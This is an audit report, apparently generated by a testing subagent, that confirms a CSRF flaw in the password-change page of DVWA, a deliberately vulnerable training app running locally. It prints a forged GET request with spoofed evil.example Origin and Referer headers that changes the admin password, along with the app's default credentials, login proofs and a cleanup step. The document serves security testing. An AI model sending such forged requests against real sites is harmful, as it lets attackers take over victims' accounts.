# H8 Independent Audit — CSRF on password change

**Hypothesis:** The password-change form at `vulnerabilities/csrf/` has no anti-CSRF token, so a forged request from another origin can change the victim's password.

**Class:** csrf  
**Location:** `vulnerabilities/csrf/`  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Target:** `http://localhost:4280` (security=low)  
**Date:** 2026-08-02

## Setup

1. Obtained a fresh session and logged in as `admin` / `password` (including DVWA login `user_token`).
2. Confirmed cookie `security=low`.
3. GET `http://localhost:4280/vulnerabilities/csrf/`.

## Observation 1 — Form lacks anti-CSRF token

The password-change form is:

```html
<form action="#" method="GET">
New password:<br />
<input type="password" AUTOCOMPLETE="off" name="password_new"><br />
Confirm new password:<br />
<input type="password" AUTOCOMPLETE="off" name="password_conf"><br />
<br />
<input type="submit" value="Change" name="Change">
</form>
```

- Method: **GET** (state-changing action via query string).
- Parameters: `password_new`, `password_conf`, `Change`.
- **No** `user_token`, CSRF nonce, or other secret field (0 matches for `user_token` / `token` in the page HTML outside unrelated nav text).

## Observation 2 — Forged request with foreign origin succeeds

Independently designed payload (own marker password `AuditH8Pass99`):

```http
GET /vulnerabilities/csrf/?password_new=AuditH8Pass99&password_conf=AuditH8Pass99&Change=Change HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<victim_session>; security=low
Referer: http://evil.example/attack.html
Origin: http://evil.example
```

**Response:** HTTP 200, body contains:

```html
<pre>Password Changed.</pre>
```

No rejection based on missing token, foreign `Referer`, or foreign `Origin`.

## Observation 3 — Password actually changed

- Login with `admin` / `AuditH8Pass99` → success (`You have logged in as 'admin'`, landed on `/index.php`).
- Login with `admin` / `password` → failure (`Login failed`, stayed on `/login.php`).

This proves the forged request was not a false-positive UI message; the account credential was mutated.

## Cleanup

Restored password with the authenticated session:

```
GET /vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change
```

Confirmed `Password Changed.` and that `admin` / `password` login works again.

## Verdict

**audited-confirmed.** At low security, the CSRF module's password-change endpoint accepts a state-changing GET authenticated only by session cookies, with no anti-CSRF token and no effective Origin/Referer validation. A cross-origin forged request (e.g. attacker page that loads that URL while the victim is logged in) can change the victim's password.

## Success criterion used

Own marker password set via forged request → response claims change → independent login proves new password works and old does not.
